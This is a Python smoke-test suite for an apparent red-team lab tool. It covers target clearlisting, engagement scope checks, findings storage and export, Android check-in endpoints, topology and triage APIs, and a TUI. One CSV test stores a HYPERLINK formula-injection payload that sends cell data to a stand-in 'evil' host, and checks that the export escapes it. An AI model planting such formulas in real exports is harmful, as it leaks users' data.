"""Smoke tests: auth, clearlist, scope, engagements, tasks, DB, API and proto."""

from __future__ import annotations

import asyncio
import csv
import ipaddress
import io
import os
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import patch

from fastapi.testclient import TestClient

from core.app import create_app
from core.config import expand_targets, is_allowed, load_config
from core.db import Database
from core.export import export_csv, export_json
from core.scope import ScopeGuard
from plugins.scannerplug.proto import ScanProgress, ScanRequest
from plugins.scannerplug.scan import parse_target

TOKEN = "test-token"


class ConfigTests(unittest.TestCase):
    def setUp(self) -> None:
        self.cfg = load_config()

    def test_loopback_allowed_public_rejected(self) -> None:
        self.assertTrue(is_allowed("127.0.0.1:8765", self.cfg))
        self.assertFalse(is_allowed("8.8.8.8", self.cfg))

    def test_cidr_expansion_and_rejection(self) -> None:
        targets, rejected = expand_targets(["127.0.0.1", "8.8.8.8"], self.cfg)
        self.assertEqual(targets, ["127.0.0.1"])
        self.assertEqual(rejected, ["8.8.8.8"])

    def test_superset_cidr_emits_only_clearlisted_hosts(self) -> None:
        cfg = dict(self.cfg)
        cfg["networks"] = [ipaddress.ip_network("192.168.56.0/26")]
        targets, rejected = expand_targets(["192.168.56.0/24"], cfg)
        self.assertTrue(all(is_allowed(t, cfg) for t in targets if not t.startswith("#")))
        self.assertTrue(any(t.startswith("192.168.56.6") for t in rejected))

    def test_parse_target_validation(self) -> None:
        self.assertEqual(parse_target("[::1]:8080", self.cfg), ("::1", [8080]))
        with self.assertRaises(ValueError):
            parse_target("127.0.0.1:99999", self.cfg)


class ScopeTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.db = Database(Path(self.tmp.name) / "lab.sqlite3")
        self.engagement = self.db.create_engagement("scope-test", ["127.0.0.1/32"])
        self.guard = ScopeGuard(self.db, load_config())

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_engagement_scope_filters_targets(self) -> None:
        self.assertTrue(self.guard.check("127.0.0.1", self.engagement["id"]).allowed)
        self.assertFalse(self.guard.check("127.0.0.2", self.engagement["id"]).allowed)
        self.assertFalse(self.guard.check("127.0.0.1", "missing").allowed)

    def test_closed_engagement_denies(self) -> None:
        self.db.set_engagement_status(self.engagement["id"], "closed")
        self.assertFalse(self.guard.check("127.0.0.1", self.engagement["id"]).allowed)


class DbTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.db = Database(Path(self.tmp.name) / "lab.sqlite3")

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_device_upsert_and_findings(self) -> None:
        self.db.upsert_device("phone-1", apps=["com.example"], root={"su": True})
        self.db.add_findings(
            [{"severity": "high", "kind": "exposed-debug-port", "target": "127.0.0.1:5555",
              "evidence": "adb tcpip reachable"}],
            scan_id="scan-1",
            device_id="phone-1",
        )
        devices = self.db.list_devices()
        self.assertEqual(devices[0]["device_id"], "phone-1")
        self.assertEqual(devices[0]["app_list"], ["com.example"])
        rows = self.db.list_findings()
        self.assertEqual(rows[0]["kind"], "exposed-debug-port")
        self.assertIn("findings", export_json(self.db))
        self.assertIn("severity", export_csv(self.db))

    def test_csv_formula_is_escaped(self) -> None:
        self.db.add_findings(
            [{"severity": "low", "kind": "x", "target": "127.0.0.1:80",
              "evidence": "=HYPERLINK(\"http://evil/?x=\"&A1,\"click\")"}],
            scan_id="scan-1",
        )
        row = next(csv.DictReader(io.StringIO(export_csv(self.db))))
        self.assertTrue(row["evidence"].startswith("'="))


class ApiTests(unittest.TestCase):
    def setUp(self) -> None:
        os.environ["REDTEAM_LAB_TOKEN"] = TOKEN
        self.tmp = tempfile.TemporaryDirectory()
        self.db = Database(Path(self.tmp.name) / "lab.sqlite3")
        self.app = create_app(db=self.db, config=load_config())
        self.client = TestClient(self.app)
        self.headers = {"Authorization": f"Bearer {TOKEN}"}

    def tearDown(self) -> None:
        os.environ.pop("REDTEAM_LAB_TOKEN", None)
        self.app.state.tasks._executor.shutdown(wait=False)
        self.tmp.cleanup()

    def test_auth_required_for_data_endpoints(self) -> None:
        self.assertEqual(self.client.get("/health").status_code, 200)
        self.assertEqual(self.client.get("/android/devices").status_code, 401)
        self.assertEqual(self.client.get("/engagements", headers=self.headers).status_code, 200)

    def test_health_lists_plugins(self) -> None:
        body = self.client.get("/health").json()
        self.assertIn("plugins.androidplug", body["plugins"])
        self.assertIn("plugins.engagementplug", body["plugins"])
        self.assertIn("plugins.scannerplug", body["plugins"])

    def test_android_checkin_and_result(self) -> None:
        r = self.client.post("/android/checkin", headers=self.headers, json={
            "device_id": "phone-2", "apps": ["a", "b"],
            "root": {"su": False}, "emulator": {"avd": True},
        })
        self.assertEqual(r.status_code, 200)
        self.assertEqual(r.json()["device_id"], "phone-2")

        r = self.client.post("/android/result", headers=self.headers, json={
            "device_id": "phone-2", "scan_id": "s2",
            "findings": [{"severity": "low", "kind": "weak-http-headers",
                          "target": "127.0.0.1:80", "evidence": "missing nosniff"}],
        })
        self.assertEqual(r.json()["stored"], 1)
        self.assertEqual(len(self.db.list_findings()), 1)

        devices = self.client.get("/android/devices", headers=self.headers).json()
        self.assertEqual(devices[0]["emulator_signals"]["avd"], True)

    def test_topology_graph_from_events_and_findings(self) -> None:
        created = self.client.post("/engagements", headers=self.headers, json={
            "name": "graph", "scope": ["127.0.0.1/32"],
        }).json()
        eid = created["id"]
        self.db.create_scan("scan-graph", engagement_id=eid)
        self.db.add_scan_event(
            "scan-graph", stage="tcp", status="open", target="127.0.0.1:8765"
        )
        self.db.add_findings(
            [{"severity": "low", "kind": "weak-http-headers",
              "target": "127.0.0.1:8765", "evidence": "missing nosniff"}],
            scan_id="scan-graph", engagement_id=eid,
        )

        graph = self.client.get(
            f"/engagements/{eid}/topology", headers=self.headers
        ).json()
        kinds = {node["kind"] for node in graph["nodes"]}
        self.assertTrue({"subnet", "host", "service", "finding"}.issubset(kinds))
        edge_kinds = {edge["kind"] for edge in graph["edges"]}
        self.assertTrue({"contains", "exposes", "finding"}.issubset(edge_kinds))
        self.assertGreater(graph["meta"]["node_count"], 0)

        detail = self.client.get(
            "/topology/nodes/host:127.0.0.1", headers=self.headers
        ).json()
        self.assertEqual(len(detail["findings"]), 1)

        finding = self.db.list_findings(engagement_id=eid)[0]
        finding_detail = self.client.get(
            f"/topology/nodes/finding:{finding['id']}", headers=self.headers
        ).json()
        self.assertEqual(len(finding_detail["findings"]), 1)

        summary = self.client.get(
            f"/engagements/{eid}/topology/summary", headers=self.headers
        ).json()
        self.assertTrue(summary["top_targets"])

    def test_verification_triage_and_recheck(self) -> None:
        created = self.client.post("/engagements", headers=self.headers, json={
            "name": "review", "scope": ["127.0.0.1/32"],
        }).json()
        eid = created["id"]
        self.db.add_findings(
            [{"severity": "low", "kind": "weak-http-headers",
              "target": "127.0.0.1:8765", "evidence": "missing nosniff"}],
            scan_id="scan-review", engagement_id=eid,
        )
        fid = self.db.list_findings(engagement_id=eid)[0]["id"]

        verification = self.client.post(
            f"/findings/{fid}/verification", headers=self.headers, json={
                "verdict": "confirmed", "confidence": 0.91, "method": "rules",
                "checks": [{"name": "headers", "result": "pass", "detail": "nosniff missing"}],
                "evidence_refs": [f"finding:{fid}"],
                "reason": "stored response headers",
            },
        )
        self.assertEqual(verification.status_code, 200, verification.text)
        self.assertEqual(verification.json()["verification"]["verdict"], "confirmed")
        self.assertGreater(verification.json()["priority"], 0)

        review = self.client.get(
            f"/findings/{fid}/review", headers=self.headers
        ).json()
        self.assertTrue(review["scope"]["allowed"])
        self.assertEqual(review["verification"]["method"], "rules")

        triage = self.client.post(
            f"/findings/{fid}/triage", headers=self.headers, json={}
        )
        self.assertEqual(triage.status_code, 200, triage.text)
        lanes = {row["lane"] for row in triage.json()["created"]}
        self.assertEqual(lanes, {"red_lane", "defend_lane"})
        rec_ids = [row["id"] for row in triage.json()["created"]]

        repeat = self.client.post(
            f"/findings/{fid}/triage", headers=self.headers, json={}
        ).json()
        self.assertEqual(repeat["created"], [])

        engagement_triage = self.client.get(
            f"/engagements/{eid}/triage", headers=self.headers
        ).json()
        self.assertEqual(engagement_triage["count"], 1)
        self.assertEqual(len(engagement_triage["items"][0]["recommendations"]), 2)

        accepted = self.client.post(
            f"/recommendations/{rec_ids[0]}/status", headers=self.headers,
            json={"status": "accepted"},
        ).json()
        self.assertEqual(accepted["status"], "accepted")

        closed = self.client.post(
            f"/recommendations/{rec_ids[0]}/recheck", headers=self.headers,
            json={"status": "closed", "scan_id": "scan-review",
                  "evidence": "headers present on recheck"},
        ).json()
        self.assertEqual(closed["status"], "closed")
        self.assertEqual(closed["recheck_scan_id"], "scan-review")
        self.assertIsNotNone(closed["closed_at"])

        graph = self.client.get(
            f"/engagements/{eid}/topology", headers=self.headers
        ).json()
        finding_node = next(n for n in graph["nodes"] if n["id"] == f"finding:{fid}")
        self.assertEqual(finding_node["verdict"], "confirmed")
        self.assertEqual(sum(n["kind"] == "control" for n in graph["nodes"]), 2)

        detail = self.client.get(
            f"/topology/nodes/finding:{fid}", headers=self.headers
        ).json()
        self.assertEqual(len(detail["recommendations"]), 2)

    def test_verification_requires_real_evidence_and_open_scope(self) -> None:
        created = self.client.post("/engagements", headers=self.headers, json={
            "name": "review-guard", "scope": ["127.0.0.1/32"],
        }).json()
        eid = created["id"]
        self.db.add_findings(
            [{"severity": "low", "kind": "weak-http-headers",
              "target": "127.0.0.1:8765", "evidence": "missing nosniff"}],
            scan_id="scan-guard", engagement_id=eid,
        )
        fid = self.db.list_findings(engagement_id=eid)[0]["id"]

        no_refs = self.client.post(
            f"/findings/{fid}/verification", headers=self.headers,
            json={"verdict": "confirmed", "confidence": 0.9},
        )
        self.assertEqual(no_refs.status_code, 400)

        bad_ref = self.client.post(
            f"/findings/{fid}/verification", headers=self.headers,
            json={"verdict": "likely", "confidence": 0.7,
                  "evidence_refs": ["finding:9999"]},
        )
        self.assertEqual(bad_ref.status_code, 400)

        self.db.set_engagement_status(eid, "closed")
        closed = self.client.post(
            f"/findings/{fid}/verification", headers=self.headers,
            json={"verdict": "likely", "confidence": 0.7,
                  "evidence_refs": [f"finding:{fid}"]},
        )
        self.assertEqual(closed.status_code, 400)

    def test_engagement_and_dry_run_task(self) -> None:
        created = self.client.post("/engagements", headers=self.headers, json={
            "name": "lab", "scope": ["127.0.0.1/32"],
        }).json()
        eid = created["id"]
        started = self.client.post(
            f"/engagements/{eid}/scan", headers=self.headers,
            json={"targets": ["127.0.0.1:8765"], "dry_run": True},
        )
        self.assertEqual(started.status_code, 200)
        scan_id = started.json()["scan_id"]

        deadline = time.monotonic() + 5
        status = {}
        while time.monotonic() < deadline:
            status = self.client.get(f"/tasks/{scan_id}", headers=self.headers).json()
            if status["status"] != "running" and status["status"] != "queued":
                break
            time.sleep(0.1)
        self.assertEqual(status["status"], "dry-run")
        stages = {e["stage"] for e in status["events"]}
        self.assertIn("dry-run", stages)
        self.assertEqual(self.db.list_findings(), [])

        report = self.client.get(f"/engagements/{eid}/report", headers=self.headers)
        self.assertEqual(report.status_code, 200)
        self.assertIn("lab", report.text)


class ProtoTests(unittest.TestCase):
    def test_messages_build_without_protoc(self) -> None:
        req = ScanRequest(targets=["127.0.0.1"], dry_run=True, rate_limit_rps=5.0)
        wire = req.SerializeToString()
        decoded = ScanRequest.FromString(wire)
        self.assertEqual(list(decoded.targets), ["127.0.0.1"])
        self.assertFalse(decoded.live)  # live scans are opt-in
        self.assertEqual(decoded.engagement_id, "")
        self.assertTrue(ScanProgress(scan_id="x", done=True).done)


class TuiTests(unittest.TestCase):
    def test_start_button_does_not_crash_the_app(self) -> None:
        """Regression: self._scan(...) must be deferred to a worker thread.

        An earlier version called it eagerly on the UI thread, so call_from_thread
        raised and Textual killed the app the moment Start scan was pressed.
        """
        from textual.widgets import Input, RichLog

        from plugins.scannerplug.tui import ScanApp

        async def run() -> None:
            app = ScanApp()
            # Force a connection failure so no worker is needed for this test.
            with patch.dict(os.environ, {"REDTEAM_LAB_GRPC": "127.0.0.1:1"}):
                async with app.run_test() as pilot:
                    app.query_one("#targets", Input).value = "127.0.0.1:8765"
                    await pilot.click("#start")
                    for _ in range(20):
                        await asyncio.sleep(0.05)
                        await pilot.pause()
                    lines = [str(line) for line in app.query_one("#log", RichLog).lines]
                    self.assertTrue(lines, "the TUI should log scan progress")

        asyncio.run(run())


if __name__ == "__main__":
    unittest.main()
